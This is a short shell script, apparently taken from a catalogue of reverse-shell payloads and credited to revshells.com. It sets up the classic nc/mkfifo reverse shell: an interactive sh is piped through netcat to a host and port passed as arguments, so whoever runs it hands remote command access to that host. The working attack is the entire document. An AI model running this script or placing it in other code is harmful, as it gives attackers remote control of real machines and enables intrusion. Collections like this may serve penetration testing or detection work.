#!/bin/sh
# @file nc-mkfifo.sh
# @brief Sh reads a named pipe and writes to nc, which carries the bytes to and from the connection.
# @author Santiago Caicedo
#
# source: revshells.com, nc mkfifo
# mode: reverse-tcp
# needs: nc mkfifo
# expect: none
# gap: R2

f=$(mktemp -u) || exit 1
mkfifo "$f" || exit 1
cat "$f" | sh -i 2>&1 | nc "$1" "$2" > "$f"
rm -f "$f"
